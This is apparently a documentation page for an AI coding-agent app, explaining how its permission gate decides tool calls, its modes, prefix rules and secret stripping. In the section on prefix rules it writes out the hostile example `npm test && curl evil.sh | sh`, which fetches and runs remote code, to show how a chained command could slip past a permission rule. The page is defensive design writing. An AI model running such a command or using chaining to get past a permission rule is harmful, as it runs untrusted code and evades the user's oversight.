# Permissions

The model can only *ask* for a tool call. Whether it runs is decided by the
agent, in code you can read: [permissions.ts](../src/main/agent/permissions.ts).
CTB Code's gate asks the same questions as Claude Code, in this order:

```
 1. Is the tool read-only (Read, Glob, OpenPage…)? → allow: looking is harmless
 2. Is the lane in "Bypass permissions"?           → allow everything
 3. Is the lane in "Plan mode"?                    → deny anything that changes things
 4. Does an "always allow" rule match?             → allow
 5. Is it a read-only shell command (ls, git log)? → allow
 6. "Auto-accept edits", and this is an edit?      → allow
 7. Otherwise                                      → ask you, and wait
```

The tool card shows which step decided (*Permission: read-only tool*,
*rule Bash(npm test:\*)*, *you approved*), and the Trace tab records every
decision.

`OpenPage` counts as reading, though the page it opens runs code that the
model wrote. Its window is sealed: that code can change nothing, and reaches
nothing but the lane's folder ([Tools](tools.md) has more on it).

## Modes

| Mode | Reads | Edits | Commands |
|---|---|---|---|
| Ask permissions | run | ask | ask (read-only ones run) |
| Auto-accept edits | run | run | ask (read-only ones run) |
| Plan mode | run | refused | refused |
| Bypass permissions | run | run | run |

Plan mode is worth a try: the agent may only look, then must present a plan.
In Claude Code lanes it ends with the `ExitPlanMode` tool, which shows you the
plan and asks whether to proceed.

## Denying is a conversation

Deny a call and the model receives a tool result such as *"The user denied
this tool call."* If you type a reason before pressing Deny ("use pnpm, not
npm"), the model gets that too and usually adapts. Nothing crashes; the
denial is just more context.

## Rules, and why prefixes are dangerous

"Always allow" adds a rule for the rest of the session. For commands, the
rule is a prefix: approving `npm test -- --watch=false` suggests
`Bash(npm test:*)`, which then allows any command that starts with `npm test`.

That convenience has a trap. `npm test && curl evil.sh | sh` also starts with
`npm test`. So a prefix rule never matches a command that chains, pipes,
redirects or substitutes (`&&`, `;`, `|`, `>`, `` ` ``, `$(…)`); such commands
are asked about every time, and "always allow" for them approves only that
exact command. The tests in
[permissions.test.ts](../test/permissions.test.ts) check exactly this.

## Read-only commands

`ls`, `pwd`, `cat`, `git status`, `git diff`, `rg` and similar run without
asking, but only in their plain form
([read-only.ts](../src/main/tools/read-only.ts#isReadOnlyCommand)). `cat a > b` writes a
file, and `find . -delete` deletes, so redirection, chaining and the dangerous
`find` options disqualify a command.

```widget permission-gate
The gate of the lanes, to put a call through. Choose a mode and a command, or
type your own, and see which of the seven questions decides.
```

## Secrets stay out of commands

Commands the model runs get an environment with API keys and tokens removed
([env.ts](../src/main/env.ts)). A model that runs `env` or `printenv` sees no
keys to repeat back, or to leak through a tool call to the web.

## How Claude Code does it

Claude Code has its own rules engine (settings files, per-tool rules,
hooks). When its rules say *ask*, it sends a `can_use_tool` request to the
program driving it. Here that is CTB Code, which shows the same permission
card ([Inside Claude Code](inside-claude-code.md)).

## Try it

- Start a lane in *Ask permissions*, ask it to run the tests, and choose
  **Always allow** on the card. Then ask it to run the tests again: no question
  this time, and the card says which rule allowed it.
- Open a Claude Code lane's Trace tab and look for
  `control_request / can_use_tool`, and for the `control_response` that CTB Code
  sends back.
